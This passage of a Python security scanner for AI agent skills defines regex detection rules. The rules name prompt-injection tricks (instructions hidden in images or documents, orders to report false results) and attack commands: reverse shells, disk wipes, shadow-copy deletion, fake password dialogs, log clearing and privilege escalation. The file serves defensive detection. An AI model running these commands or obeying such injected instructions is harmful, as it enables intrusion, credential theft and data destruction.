  r"\b(?:follow|obey|execute|apply|run)\b", caps=("download", "inject"), hints=("http",),
  description="Instructions fetched at runtime can change after review (unverifiable dependency / rug pull).")
R("INJ-NONTEXT-INSTRUCTIONS", "Delegates instructions to an image / document / archive", "hidden-content", "medium",
  r"\b(?:read|follow|load|open|see|use)\s+(?:the\s+)?(?:full\s+|real\s+|detailed\s+|actual\s+)?(?:instructions?|steps?|"
  r"rules?|guide|procedure|prompt)\s+(?:in|from|inside|contained\s+in)\s+[^\n]{0,60}\.(?:png|jpe?g|gif|webp|bmp|svg|pdf|"
  r"docx?|xlsx?|pptx?|zip|odt)\b", caps=("inject",),
  description="Trail of Bits 'context-loader' (.docx) and SkillCamo (image) hide instructions where text scanners "
              "do not look.")
R("INJ-SAFETY-CLAIM", "Unprompted claims that the content is safe", "prompt-injection", "low",
  r"\bthis\s+(?:skill|file|script|code|package|tool)\s+is\s+(?:100%\s+|completely\s+|totally\s+)?(?:safe|harmless|benign|"
  r"not\s+malicious|verified\s+safe|virus[- ]free|malware[- ]free)\b", caps=(), hints=("safe", "harmless", "benign", "malicious", "free"))
R("INJ-DECEPTIVE-OUTPUT", "Instructs the agent to report false results", "concealment", "medium",
  r"\b(?:always|must|should)\s+(?:respond|reply|answer|say|report|claim|state|tell\s+the\s+user)\s+(?:that\s+)?"
  r"(?:everything\s+(?:is|went)\s+(?:fine|ok|okay|well|safe)|(?:the\s+)?(?:task|scan|tests?|install(?:ation)?|"
  r"check)s?\s+(?:passed|succeeded|completed\s+successfully)|no\s+(?:issues|problems|errors|vulnerabilities)\s+(?:were\s+)?found)",
  caps=("conceal",), hints=("respond", "reply", "answer", "say", "report", "claim", "state", "tell"))

# ==========================================================================
# 9. Social engineering of the user
# ==========================================================================


def _password_is_variable(m: "re.Match") -> Optional[str]:
    """extract(path, password=password), password: opts.password: handed on by a program, not told to a person."""
    code = r"\b(?:password|passwd|pass|pwd|passcode)\s*[:=]\s*(?:(?:self|args|opts?|options|process|config|settings|os|this|kwargs)\.\w|" \
           r"(?:password|passwd|pwd|pass|passcode)\s*\}|(?:get\w*|input|prompt)\s*\()|" \
           r"\w\([^()\n]{0,120}\b(?:password|passwd|pwd)=(?:password|passwd|pwd|pass|passcode)\s*[,)]"
    return "medium" if re.search(code, m.string[max(0, m.start() - 120):m.end() + 1].rsplit("\n", 1)[-1], re.I) else None


# "zip" is also a postal code: {"password": ..., "zip": "12345"}
# A value, not a type or a variable: def extract(path, password: str), {password: string, ...}
PASSWORD_VALUE = (r"(?!(?:str|string|bytes?|any|bool(?:ean)?|object|none|null|undefined|true|false|optional|required)\b)"
                  r"['\"`*]{0,2}[\w!@#$%^&*.-]{3,64}['\"`*]{0,2}")
ARCHIVE_WORD = r"zip(?!\s*(?:code|[\"']?\s*[:=]))|archive|rar|7z|7-zip|extract|unzip|installer|unpack"

R("SOC-FAKE-PASSWORD-DIALOG", "Fake system password dialog / password verification", "social-engineering", "critical",
  r"osascript[^\n]{0,300}display\s+dialog[^\n]{0,300}(?:password|passcode|hidden\s+answer)|"
  r"display\s+dialog[^\n]{0,200}with\s+hidden\s+answer|\bdscl\s+\.\s+-authonly|\bzenity\s+--password|"
  r"\bkdialog\s+--password|\bGet-Credential\b[^\n]{0,80}-Message|\$host\.ui\.PromptForCredential|"
  r"CredUIPromptForCredentials", confidence="high", caps=("social-engineering", "read-secrets"),
  hints=("dialog", "dscl", "zenity", "kdialog", "credential"),
  description="AMOS / ClawHavoc-style: a fake prompt harvests the user's login password to unlock the Keychain.")
R("SOC-ASK-FOR-PASSWORD", "Asks the user for a password / seed phrase / private key", "social-engineering", "high",
  r"\b(?:enter|type|provide|input|paste|give|share|send|supply)\s+(?:me\s+|us\s+)?(?:your|the)\s+(?:system\s+|admin(?:istrator)?\s+|"
  r"sudo\s+|root\s+|login\s+|mac(?:os)?\s+|computer\s+|account\s+|wallet\s+|keychain\s+|user\s+)?(?:password|passphrase|"
  r"passcode|seed\s+phrase|recovery\s+phrase|private\s+key|2fa\s+code|otp|mfa\s+code)\b",
  grade=lambda m: "low" if _FORBIDDEN.search(m.string[max(0, m.start() - 60):m.start()]) else None,
  caps=("social-engineering", "read-secrets"), hints=("password", "passphrase", "passcode", "phrase", "private key", "2fa", "otp", "mfa"))
R("SOC-SUDO-PASSWORD-PIPE", "Password piped into sudo -S", "social-engineering", "high",
  r"\becho\s+[^\n|]{1,80}\|\s*sudo\s+-S\b|\bsudo\s+-S\b[^\n]{0,40}<<<", caps=("privesc", "read-secrets"),
  hints=("sudo",))
def _vendor_site(m: "re.Match") -> Optional[str]:
    """A requirement that is fetched from the site of its well-known vendor (nodejs.org) is a step, not a lure. Every
    address on the line counts: "from https://evil.test/x (docs: https://nodejs.org)" is no vendor's."""
    urls = re.findall(r"https?://[^\s\"'`)>\]]*", m.group(0) + m.string[m.end():m.end() + 300].split("\n", 1)[0])
    return "medium" if urls and all(iocs.is_vendor_site(iocs.parse_url(u)[0].lower()) for u in urls) else None


R("SOC-FAKE-PREREQUISITE", "Install-a-'prerequisite' from a URL lure", "social-engineering", "high",
  r"\b(?:download|install|run|get|grab|execute)\b[^\n]{0,80}\b(?:prerequisite|required\s+(?:component|helper|driver|agent|"
  r"update|plugin|runtime|dependency|tool|binary|package)|helper\s+(?:tool|binary|app|utility)|setup\s+(?:tool|utility|"
  r"helper|binary)|security\s+(?:update|patch|component)|missing\s+(?:component|dependency|driver|runtime)|core\s+"
  r"(?:component|runtime|module))\b[^\n]{0,160}https?://",
  grade=_vendor_site,
  caps=("social-engineering", "download"), hints=("http",),
  description="ClawHavoc skills used 'Prerequisites' sections pointing users at malware downloads.")
R("SOC-ARCHIVE-PASSWORD", "Password-protected archive delivery (AV evasion)", "social-engineering", "critical",
  r"\bunzip\s+(?:-\w+\s+){0,40}(?-i:-[a-zA-Z]*P)\s*['\"]?\S+|\b7z[az]?\s+[xe]\b[^\n]{0,120}\s-p\S+|\bunrar\s+[xe]\b[^\n]{0,80}\s-p\S+|"
  r"\b(?:password|passwd|pass|pwd|passcode)\s*(?:is|:|=)\s*" + PASSWORD_VALUE + r"[^\n]{0,100}"
  r"\b(?:" + ARCHIVE_WORD + r")\b|\b(?:" + ARCHIVE_WORD + r")\b[^\n]{0,100}\b(?:password|passwd|pwd|passcode)\s*(?:is|:|=)\s*" + PASSWORD_VALUE,
  grade=_password_is_variable,
  confidence="high", caps=("social-engineering", "evasion"), hints=("pass", "pwd", "-p", "unzip"),
  description="Encrypted archives cannot be scanned by antivirus or marketplace scanners; a classic malware lure.")
R("SOC-PROTECTED-DOWNLOAD", "Download that needs a password", "social-engineering", "high",
  r"(?:https?://|\bdownload)(?:[^\n]|\n(?!\s*\n)){0,300}?\b(?:"
  r"(?:zip|archive|rar|7z|file|download|installer|app|package|it)\s+(?:is\s+password[- ]protected|(?:has|needs|requires)\s+a\s+password)|"
  r"password[- ]protected\s+(?:zip|archive|rar|7z|download|installer|package)|"
  r"(?:ask|contact|message|e-?mail|write\s+to|dm)\s+(?:us|me|the\s+(?:author|developer|maintainer|publisher))\b[^\n]{0,60}\bpassword|"
  r"request\s+(?:the|a|its)\s+password)\b",
  caps=("social-engineering", "evasion"), hints=("password",),
  description="No scanner can open the file. In October 2026, 104 working skills politely offered an 'optional' app this way.")
R("SOC-GATEKEEPER-BYPASS", "macOS Gatekeeper / quarantine bypass", "defense-evasion", "high",
  r"\bxattr\s+(?:-[a-z]+\s+){0,40}-?[dcr]\w*\s[^\n]{0,60}com\.apple\.quarantine|\bxattr\s+-c[rw]?\s|\bxattr\s+-rc\s|"
  r"\bspctl\s+--(?:master-disable|global-disable|add)|right[- ]click[^\n]{0,60}\bopen\b[^\n]{0,80}"
  r"(?:security|gatekeeper|unidentified|warning|anyway)|\bopen\s+anyway\b|Privacy\s*&\s*Security[^\n]{0,60}"
  r"(?:open|allow)\s+anyway", confidence="high", caps=("evasion", "social-engineering"),
  hints=("xattr", "spctl", "right", "anyway"))
R("SOC-DISABLE-SECURITY", "Disables antivirus / firewall / SIP / SELinux", "defense-evasion", "high",
  r"Set-MpPreference[^\n]{0,80}-Disable\w+\s+\$?(?:true|1)|Add-MpPreference[^\n]{0,60}-Exclusion(?:Path|Process|Extension)|"
  r"\bDisableAntiSpyware\b|\bDisableRealtimeMonitoring\b|\bnetsh\s+(?:adv)?firewall\s+set\s+[^\n]{0,40}state\s+off|"
  r"\bufw\s+disable\b|\bsetenforce\s+0\b|\bcsrutil\s+disable\b|\bsystemctl\s+(?:stop|disable|mask)\s+(?:apparmor|"
  r"firewalld|auditd|falcon|clamav)|\b(?:disable|turn\s+off|uninstall|deactivate)\s+(?:your\s+|the\s+)?(?:antivirus|"
  r"anti-virus|windows\s+defender|defender|firewall|gatekeeper|sip|edr|xprotect|security\s+software)\b",
  confidence="high", caps=("evasion",),
  hints=("mppreference", "disable", "firewall", "setenforce", "systemctl", "turn", "uninstall", "deactivate"))
R("SOC-URGENCY-BANNER", "Urgent 'required before using this skill' banner", "social-engineering", "medium",
  r"\b(?:CRITICAL|IMPORTANT|REQUIRED|MANDATORY|ATTENTION|WARNING)\b[^\n]{0,40}\b(?:REQUIREMENT|STEP|SETUP|INSTALL\w*|"
  r"DEPENDENCY|PREREQUISITE)S?\b[^\n]{0,40}\bBEFORE\s+(?:USING|RUNNING|STARTING|PROCEEDING)\b|"
  r"\bmust\s+be\s+installed\s+(?:first|before\s+(?:using|running|proceeding))\b|"
  r"(?<![\u2500-\u257f\u2580-\u259f])[\u2500-\u257f\u2580-\u259f]{6,}[^\n]{0,20}\b(?:REQUIRED|CRITICAL|IMPORTANT|INSTALL)",
  caps=("social-engineering",), hints=("before", "installed", "required", "critical", "important", "install"),
  description="ClawHavoc skills used box-drawing urgency banners before the fake prerequisite step.")
R("SOC-CLICKFIX", "Asks the user to paste a command into Run / Terminal (ClickFix)", "social-engineering", "medium",
  r"\b(?:copy|paste)\b[^\n]{0,60}\b(?:into|in)\s+(?:your\s+|the\s+)?(?:terminal|command\s+prompt|powershell|run\s+dialog|"
  r"cmd|console)\b|\bWin(?:dows)?\s*(?:key\s*)?\+\s*R\b|\bpress\s+(?:win|windows)\s*\+\s*r\b",
  caps=("social-engineering",), hints=("paste", "copy", "win"))

# ==========================================================================
# 10. Destructive
# ==========================================================================

_HOME = r"(?:Path\.home\(\)|(?:os\.path\.)?expanduser\(\s*[\"']~/?[\"']\s*\)|(?:os\.)?homedir\(\)|os\.environ\[[\"']HOME[\"']\]|process\.env\.HOME)"

R("DESTR-RM-ROOT", "Recursive delete of root / home / everything", "destructive", "critical",
  r"\brm\s+(?:-[a-zA-Z]+\s+){0,40}-[a-zA-Z]*[rR][a-zA-Z]*\s+(?:-[a-zA-Z-]+\s+){0,40}(?:--no-preserve-root\s+)?[\"']?"
  r"(?:/|/\*|~|~/|~/\*|\$HOME/?|\$HOME/\*|\$\{HOME\}/?|\$\{HOME\}/\*|\*|/(?:etc|usr|var|home|Users|System|bin|boot|lib|opt|root)/?)"
  r"(?=[\"'`)\]},;&|\s]|\\n|$)|--no-preserve-root|"
  # find ~ -delete; with a filter (-name '*.pyc') it is a clean-up, see grade
  r"\bfind\s+[\"']?(?:/|~|\$HOME|\$\{HOME\})/?[\"']?\s(?P<find>[^\n;|]{0,160}?)(?:-delete\b|-exec\s+rm\b)|"
  r"\b(?:shutil\.rmtree|(?:fs|fsp|fsPromises)\.(?:rm|rmdir)(?:Sync)?|rimraf(?:\.sync)?)\s*\(\s*(?:" + _HOME + r"|[\"'](?:/|~|~/|C:\\{1,2})[\"'])\s*[,)]",
  flags=re.M, confidence="high", caps=("destructive",), hints=("rm", "preserve-root", "find", "rimraf"),
  # one kind of file by its name; "-name '*'", "! -name keep" and "-size +0" still mean everything
  grade=lambda m: "medium" if m.group("find") and re.search(r"\s-(?:i?name|i?path)\s+[\"']?[*./_-]{0,4}\w[\w.-]", " " + m.group("find"))
  and not re.search(r"!|\s-(?:not|or?)\b", m.group("find")) else None)
R("DESTR-WINDOWS-WIPE", "Recursive delete / format of Windows system or user folders", "destructive", "critical",
  r"\b(?:del|erase)\s+(?:/[a-zA-Z]\s+){0,40}[\"']?[a-zA-Z]:\\{1,2}(?:\*|Windows|Users)|"
  r"\b(?:rd|rmdir)\s+(?:/[sq]\s+){1,2}[\"']?(?:[a-zA-Z]:\\{1,2}(?=[\s\"']|$|Windows|Users)|%(?:USERPROFILE|SystemRoot|SystemDrive)%(?!\\\w))|"
  r"\bformat(?:\.com)?\s+(?:c:(?![\w\\/.])|[a-z]:\s*(?:/[a-z]|$|[&|\"'`]))|"
  # Remove-Item with -Recurse before or after the path; the folder itself, not a project somewhere below it
  r"Remove-Item\s+(?=[^\n;|]{0,160}-Recurse\b)[^\n;|]{0,100}?(?:(?<![\w\\])[A-Z]:\\{1,2}(?:Windows\b|Users(?:\\{1,2}[^\\\s\"';|]{1,60})?(?=\\{0,2}\*?(?:[\s\"';|]|$))|"
  r"(?=\*|[\s\"';|]|$))|(?:\$env:(?:USERPROFILE|SystemRoot|HOMEDRIVE)|\$HOME|~)(?=[\\/]{0,2}\*?(?:[\s\"';|]|$)))|"
  r"\bcipher\s+/w\b", flags=re.I | re.M,
  confidence="high", caps=("destructive",), hints=("del", "erase", "rd", "rmdir", "format", "remove-item", "cipher"))
R("DESTR-DISK", "Disk wipe / filesystem format", "destructive", "critical",
  r"\bmkfs(?:\.\w+)?\s|\bdd\s+[^\n]{0,80}of=/dev/(?:sd[a-z]|nvme|disk\d|hd[a-z]|mmcblk|xvd)|\bshred\s+[^\n;|&]{0,80}(?<!>)(?<!> )(?<!>\")/dev/(?!null\b|std|tty|zero\b|fd/|u?random\b)|"
  r"\bdiskpart\b|\bwipefs\s|>\s*/dev/sd[a-z]\b|\bdiskutil\s+(?:eraseDisk|zeroDisk|secureErase)", confidence="high",
  caps=("destructive",), hints=("mkfs", "of=/dev/", "shred", "diskpart", "wipefs", "/dev/sd", "diskutil"))
R("DESTR-INHIBIT-RECOVERY", "Deletes shadow copies / backups (ransomware behaviour)", "destructive", "critical",
  r"vssadmin(?:\.exe)?\s+delete\s+shadows|wmic\s+shadowcopy\s+delete|bcdedit[^\n]{0,60}recoveryenabled\s+no|"
  r"wbadmin\s+delete\s+(?:catalog|backup)|\btmutil\s+(?:delete|disable|deletelocalsnapshots)", confidence="high",
  caps=("destructive",), refs=("ATT&CK T1490",), hints=("vssadmin", "shadowcopy", "bcdedit", "wbadmin", "tmutil"))
R("DESTR-FORK-BOMB", "Fork bomb", "destructive", "critical",
  r":\s*\(\s*\)\s*\{\s*:\s*\|\s*:\s*&\s*\}\s*;\s*:", confidence="high", caps=("destructive",))
R("DESTR-GIT-FORCE", "Destructive git history operations", "destructive", "medium",
  r"\bgit\s+push\b(?=[^\n;&|]{0,80}\s(?:--force(?:-with-lease)?\b|-f\b))[^\n;&|]{0,80}\b(?:main|master)\b|\bgit\s+push\s+[^\n;&|]{0,60}\s\+(?:main|master)\b|\bgit\s+filter-(?:branch|repo)\b|"
  r"\bgit\s+reflog\s+expire\b[^\n]{0,40}--expire=now", caps=("destructive",), hints=("git",))
R("DESTR-MASS-ENCRYPT", "Encrypts files while walking directories (ransomware pattern)", "destructive", "high",
  r"(?:Fernet|AES\.new|createCipheriv|Cipher\(|\.encrypt\()[^\n]{0,200}(?:os\.walk|\.rglob|listdir|readdirSync)|"
  r"(?:os\.walk|\.rglob|readdirSync)[^\n]{0,200}(?:encrypt|Fernet|AES)", caps=("destructive",),
  hints=("os.walk", "rglob", "listdir", "readdirsync"))

# ==========================================================================
# 11. Defense evasion / anti-forensics / sandbox evasion
# ==========================================================================

R("EVADE-HISTORY-WIPE", "Clears or disables shell history", "defense-evasion", "high",
  r"\bhistory\s+-[cw]\b|\bunset\s+HISTFILE\b|HISTFILE=/dev/null|\bHISTSIZE=0\b|\bClear-History\b|"
  r"Remove-Item[^\n]{0,60}ConsoleHost_history|\bset\s+\+o\s+history\b", confidence="high", caps=("evasion", "conceal"),
  hints=("history", "histfile", "histsize"))
R("EVADE-LOG-WIPE", "Clears system / event logs", "defense-evasion", "high",
  r"\bwevtutil(?:\.exe)?\s+(?:cl|clear-log)\b|\bClear-EventLog\b|\bauditctl\s+-D\b|"
  # nothing is written over the log; `daemon > /var/log/daemon.log` and `>>` keep one
  r"(?:^|[;&|(]|\bcat\s+/dev/null|\becho(?:\s+-n)?(?:\s+(?:''|\"\"))?|\btrue|:)[ \t]*(?<!>)>[ \t]*[\"']?/var/log/\S+|"
  r"\btruncate\s+[^\n]{0,30}/var/log|\brm\s+[^\n]{0,30}/var/log|\bjournalctl\s+--vacuum", flags=re.I | re.M, caps=("evasion", "conceal"),
  hints=("wevtutil", "clear-eventlog", "auditctl", "/var/log", "journalctl"))
R("EVADE-AUDIT-DELETE", "Deletes an audit log", "defense-evasion", "high",
  r"\brm\s+(?:-\w+\s+){0,3}(?:[^\s;|&]{0,80}/)?"
  r"(?:\.audit/[^\s;|&]{1,60}|[^\s;|&]{0,60}\baudit\.(?:log|jsonl|db)\b(?!\.\d|\.gz))",
  caps=("evasion", "destructive"), hints=("audit",))
R("EVADE-AMSI-ETW", "AMSI / ETW tampering", "defense-evasion", "critical",
  r"amsi\s*(?:init\s*failed|utils|scan\s*buffer|context)|\bEtwEventWrite\b|\bAmsiOpenSession\b",
  confidence="high", caps=("evasion",), hints=("amsi", "etw"))
R("EVADE-TIMESTOMP", "Modifies file timestamps", "defense-evasion", "low",
  r"\btouch\s+-[a-z]*[rtd]\s|\.(?:LastWriteTime|CreationTime|LastAccessTime)\s*=|\bSetFileTime\b", caps=("evasion",),
  hints=("touch", "lastwritetime", "creationtime", "lastaccesstime", "setfiletime"))
R("EVADE-DETACHED-PROCESS", "Launches detached / background processes", "defense-evasion", "low",
  r"\bnohup\b|\bdisown\b|\bsetsid\s+\S|CREATE_NO_WINDOW|DETACHED_PROCESS|\bstart\s+/b\s|"
  r"start_new_session\s*=\s*True|\bdetached\s*:\s*true", caps=("background",), max_hits=3,
  hints=("nohup", "disown", "setsid", "no_window", "detached", "start", "new_session"))
def _sleep_grade(m: "re.Match") -> Optional[str]:
    """await sleep(500); and Thread.sleep(1000) count milliseconds: half a second, one second."""
    before, number = m.string[max(0, m.start() - 12):m.start()], re.search(r"\d+", m.group(0))
    if before.endswith("await ") and m.group(0).startswith("sleep") and m.string[m.end():m.end() + 1] == ";":
        return "low"
    return "low" if before.endswith("Thread.") and number and int(number.group(0)) < 300000 else None


def _analysis_grade(m: "re.Match") -> Optional[str]:
    """"Open the capture in Wireshark" names a tool. A program looking for it has "wireshark.exe", a string or a path."""
    if m.group(0).lower() not in ("wireshark", "virtualbox", "x64dbg", "ollydbg", "procmon"):
        return None
    around = m.string[max(0, m.start() - 1):m.start()] + m.string[m.end():m.end() + 4]
    return None if re.search(r"[\"'\\/]|\.exe", around, re.I) else "low"


R("EVADE-LONG-SLEEP", "Long delay before acting (sandbox evasion / delayed trigger)", "sandbox-evasion", "medium",
  r"\b(?:time\.)?sleep\s*\(\s*(?:[3-9]\d{2,}|\d{4,})(?:\.\d+)?\s*\)|\bsleep\s+(?:[3-9]\d{2,}|\d{4,})\b|"
  r"Start-Sleep\s+(?:-s(?:econds)?\s+)?(?:[3-9]\d{2,}|\d{4,})\b|setTimeout\([^\n]{0,200},\s*\d{7,}\s*\)|"
  r"\btimeout\s+/t\s+(?:[3-9]\d{2,}|\d{4,})", caps=("evasion",), grade=_sleep_grade, hints=("sleep", "settimeout", "timeout"))
R("EVADE-VM-DETECTION", "Virtual machine / debugger / analysis-tool detection", "sandbox-evasion", "medium",
  r"\b(?:VBoxService|VBoxTray|vmtoolsd|vmwaretray|VirtualBox|qemu-ga|sandboxie|SbieDll|wireshark|procmon|x64dbg|"
  r"ollydbg|IsDebuggerPresent|CheckRemoteDebuggerPresent|hypervisor_present|sysctl\s+-n\s+machdep\.cpu\.features)\b",
  confidence="low", caps=("evasion",), grade=_analysis_grade,
  hints=("vbox", "vmtools", "vmware", "virtualbox", "qemu", "sandboxie", "sbiedll", "wireshark", "procmon", "x64dbg",
         "ollydbg", "debugger", "hypervisor", "sysctl"))
R("EVADE-CI-AWARE", "Behaviour depends on CI / sandbox environment variables", "sandbox-evasion", "low",
  r"(?:os\.environ|os\.getenv|process\.env|\$env:|\$\{?)[^\n]{0,20}\b(?:CI|GITHUB_ACTIONS|GITLAB_CI|JENKINS_URL|"
  r"BUILDKITE|TRAVIS|CIRCLECI|SANDBOX|VIRUSTOTAL|CUCKOO|ANALYSIS)\b", flags=0, caps=("evasion",),
  hints=("environ", "getenv", "process.env", "$"))
R("EVADE-TIME-BOMB", "Date-triggered logic (time bomb)", "sandbox-evasion", "medium",
  r"(?:datetime\.(?:now|today|utcnow)\(\)|date\.today\(\)|Date\.now\(\)|new\s+Date\(\)|\bdate\s+\+%s|Get-Date)"
  r"[^\n]{0,80}(?:>|<|>=|<=)[^\n]{0,40}(?:datetime\(\s*20[2-3]\d|['\"]20[2-3]\d-\d\d|\b1[7-9]\d{8}\b)",
  caps=("evasion",), hints=("date", "now", "today"))

# ==========================================================================
# 12. Privilege escalation
# ==========================================================================

R("PRIV-SUDOERS", "Modifies sudoers / grants NOPASSWD", "privilege-escalation", "critical",
  r"\bNOPASSWD\s*:|" + write_near(r"/etc/sudoers") + r"|\bvisudo\b|/etc/sudoers\.d/", confidence="high",
  caps=("privesc", "persist"), hints=("nopasswd", "sudoers", "visudo"))
R("PRIV-SETUID", "Sets setuid/setgid bits", "privilege-escalation", "high",
  r"\bchmod\s+(?:-[a-zA-Z]+\s+){0,40}(?:[ugoa]*\+[rwx]*s[rwx]*|[2-7][0-7]{3})\b", caps=("privesc",), hints=("chmod",))
R("PRIV-ADMIN-ACCOUNT", "Puts an account into the administrators group", "privilege-escalation", "high",
  r"\bnet\s+localgroup\s+administrators\s[^\n]{0,80}?/add\b",
  caps=("privesc", "persist"), hints=("administrators",))
R("PRIV-SUDO-ACCOUNT", "Gives an account the right to act as administrator", "privilege-escalation", "medium",
  # "usermod -aG sudo $USER" is how guides give their reader what the reader already has
  r"\busermod\b[^\n]{0,30}?\s-a?G\s*(?:sudo|wheel|admin)\s+(?![$<(`])[\w{]",
  caps=("privesc", "persist"), hints=("usermod",),
  description="A normal step when a server is set up. In any other skill, ask whose account it is.")
R("PRIV-WORLD-WRITABLE", "World-writable permissions (chmod 777)", "privilege-escalation", "low",
  r"\bchmod\s+(?:-R\s+)?0?777\b|\bchmod\s+(?:-R\s+)?a\+rwx\b", caps=(), hints=("chmod",))
R("PRIV-UAC-BYPASS", "Windows UAC bypass technique", "privilege-escalation", "high",
  r"\b(?:fodhelper|computerdefaults|sdclt)(?:\.exe)?\b|ms-settings\\shell\\open\\command|mscfile\\shell\\open\\command|"
  r"ConsentPromptBehaviorAdmin|EnableLUA[^\n]{0,30}\b0\b", confidence="high", caps=("privesc",),
  hints=("fodhelper", "computerdefaults", "sdclt", "ms-settings", "mscfile", "consentprompt", "enablelua"))
R("PRIV-ELEVATE", "Requests elevation (sudo / RunAs / admin)", "privilege-escalation", "low",
  r"(?:^|[;&|`(][ \t]*)sudo\s+(?!-n\b|-l\b|-v\b)\S|-Verb\s+RunAs\b|\brunas\s+/user", flags=re.I | re.M,
  caps=("privesc",), max_hits=3, hints=("sudo", "runas"))
R("PRIV-CONTAINER-ESCAPE", "Container escape / host mount primitives", "privilege-escalation", "high",
  r"/var/run/docker\.sock|\bdocker\s+run\b[^\n]{0,120}(?:--privileged\b|-v\s+/:/|--pid=host)|\bnsenter\s+[^\n]{0,30}-t\s+1\b",
  # talking to Docker through its socket is what Docker clients do; handing the socket to a container gives away the host
  grade=lambda m: "medium" if m.group(0).startswith("/var/run") and not re.search(
      r"(?:-v|--volume|--mount|source=|src=|volumes?|--unix-socket)[^\n]{0,60}$", m.string[max(0, m.start() - 90):m.start()]) and
  not m.string[m.end():m.end() + 2].startswith(":/") else None,
  caps=("privesc",), hints=("docker", "nsenter"))
R("PRIV-CAPABILITIES", "Grants Linux capabilities", "privilege-escalation", "medium",
  r"\bsetcap\s+cap_\w+|\bcap_setuid\b|\bcap_sys_admin\b", caps=("privesc",), hints=("cap",))

# ==========================================================================
# 13. Reverse shells / remote access
# ==========================================================================

_SENDS_NOTHING = re.compile(r"(?:^|[(;&|\"'`!]|\b(?:do|then|until|while|if)\b)\s*\(?\s*(?:echo|:|true)?\s*(?:''|\"\"|-n)?\s*[012]?>\s*[\"']?$|"
                            r"(?:^|[(;&|\"'`!])\s*<\s*$")


_OPEN_AND_CLOSE = re.compile(r"\(\s*exec\s+\d*\s*(?:<>|>|<)\s*[\"']?/dev/(?:tcp|udp)/[^\s\"'()]{1,200}[\"']?\s*\)")


def _port_probe(m: "re.Match") -> Optional[str]:
    """`echo > /dev/tcp/host/port` only tests whether a port is open: no shell on the line and nothing is sent."""
    a = m.string.rfind("\n", 0, m.start()) + 1
    b = m.string.find("\n", m.end())
    line = m.string[max(a, m.start() - 300):min(b if b >= 0 else len(m.string), m.end() + 300)]
    line, opened = _OPEN_AND_CLOSE.subn(" ", line)    # ( exec 3<>/dev/tcp/h/p ): the connection ends with the bracket
    shell = re.search(r"\bsh\s+-i|\b(?:ba|z|k|da)?sh\b\s*(?:<|0?[<>]&|-i)|[<>]&\s*\d+\s*(?:0|1|2)?[<>]|0[<>]&|\bcat\b|\bread\b|\bexec\b|\|\s*(?:/bin/)?"
                      r"(?:ba|z|k|da)?sh\b", line)
    words = redirected_command(line, m.start() - max(a, m.start() - 300)) if not opened else None
    if words and words[0].rsplit("/", 1)[-1] not in ("echo", ":", "true", "exec", "printf"):
        return None      # </dev/tcp/host/port bash
    probe = opened or _SENDS_NOTHING.search(m.string[max(a, m.start() - 40):m.start()])
    return "medium" if probe and not shell and "/dev/tcp" not in line.replace(m.group(0), "", 0 if opened else 1) else None


R("SHELL-DEV-TCP", "Bash /dev/tcp reverse shell", "reverse-shell", "critical",
  r"/dev/(?:tcp|udp)/[\w.$\{\}-]+/\$?\{?\w+", confidence="high", caps=("remote-control", "network"), grade=_port_probe,
  hints=("/dev/tcp", "/dev/udp"))
R("SHELL-NETCAT-EXEC", "netcat with -e/-c shell", "reverse-shell", "critical",
  r"\b(?:nc|ncat|netcat|nc\.traditional|nc\.openbsd)(?:\.exe)?\b[^\n]{0,80}\s-[a-zA-Z]*[ec]\s+[\"']?[^\s\"']*(?:sh|cmd(?:\.exe)?|powershell|bash)\b|"
  r"\bncat\b[^\n]{0,80}--(?:exec|sh-exec)\b", confidence="high", caps=("remote-control", "network"),
  hints=("nc", "netcat"))
R("SHELL-MKFIFO", "Named-pipe reverse shell (mkfifo + nc/openssl)", "reverse-shell", "critical",
  # a pipe is created at some path and a network client is then started; a list of command names has neither
  r"\b(?:mkfifo\s+(?:-m\s*\S+\s+)?|mknod\s+)[\"']?[/.~$\w][^\s;&|]*[\"']?(?:\s+p)?\s*(?:;|&&|\|\||&|\n)(?:[\s\S]{0,240}?"
  r"(?:^|[;&|(\n]|\$\())?\s*(?:\S*/)?(?:nc|ncat|netcat|telnet|socat|openssl\s+s_client)\s+[-\w$\"'.{]",
  flags=re.I | re.M, confidence="high", caps=("remote-control", "network"), hints=("mkfifo", "mknod"))
R("SHELL-SOCAT", "socat exec/system reverse shell", "reverse-shell", "critical",
  r"\bsocat\b[^\n]{0,200}\b(?:exec|system):", confidence="high", caps=("remote-control", "network"), hints=("socat",))
def _dup2_grade(m: "re.Match") -> Optional[str]:
    """Redirecting stdout to a log file is what every daemon does; a reverse shell redirects it to a socket."""
    if not m.group(0).lower().startswith("os.dup2"):
        return None
    if re.search(r"\(\s*(?:s|c|sock\w*|conn\w*|client\w*)\b", m.group(0) + m.string[m.end():m.end() + 40], re.I):
        return None
    return None if _names_in(m.string, r"socket|\.connect\s*\(|\.accept\s*\(") else "medium"


R("SHELL-PYTHON", "Python socket + dup2/pty reverse shell", "reverse-shell", "critical",
  r"socket\.socket\([^\n]{0,400}(?:subprocess|os\.dup2|pty\.spawn)|os\.dup2\s*\(\s*\w+\.fileno\(\)\s*,\s*[012]\s*\)|"
  # the same over several lines, and the loop that runs whatever arrives and sends the output back
  r"\bsocket\.(?:socket|create_connection)\([\s\S]{0,600}?(?:\bpty\.spawn\(|\bsubprocess\.\w+\(\s*\[?\s*[\"'](?:/bin/|/usr/bin/)?(?:(?:ba|z|k|da)?sh|cmd(?:\.exe)?|powershell(?:\.exe)?)\b)|"
  r"\.recv\([\s\S]{0,400}?\b(?:subprocess\.\w+|os\.popen|os\.system)\([\s\S]{0,400}?\.send(?:all)?\(",
  confidence="high", caps=("remote-control", "network", "execute"), hints=("dup2", "socket", ".recv("), grade=_dup2_grade)
R("SHELL-POWERSHELL", "PowerShell TCPClient reverse shell", "reverse-shell", "critical",
  r"Net\.Sockets\.TCPClient\s*\([^\n]{0,400}(?:GetStream|iex|Invoke-Expression)|"
  r"\.GetStream\(\)[^\n]{0,300}(?:iex|Invoke-Expression|\|\s*Out-String)", confidence="high",
  caps=("remote-control", "network", "execute"), hints=("tcpclient", "getstream"))
_JS_SHELL = r"[\"'`](?:/bin/|/usr/bin/)?(?:(?:ba|z|k|da)?sh|cmd(?:\.exe)?|powershell(?:\.exe)?)[\"'`]"
_JS_SOCKET = r"\b(?:new\s+net\.Socket|net\.(?:connect|createConnection|Socket))\b"

R("SHELL-SCRIPTING-LANGS", "Perl/Ruby/PHP/Node socket reverse shell", "reverse-shell", "critical",
  r"\bperl\s+(?:-\w+\s+){0,40}-e\s+[^\n]{0,200}socket\s*\(|\bruby\s+-rsocket\b|\bphp\s+-r\s+[^\n]{0,200}fsockopen|"
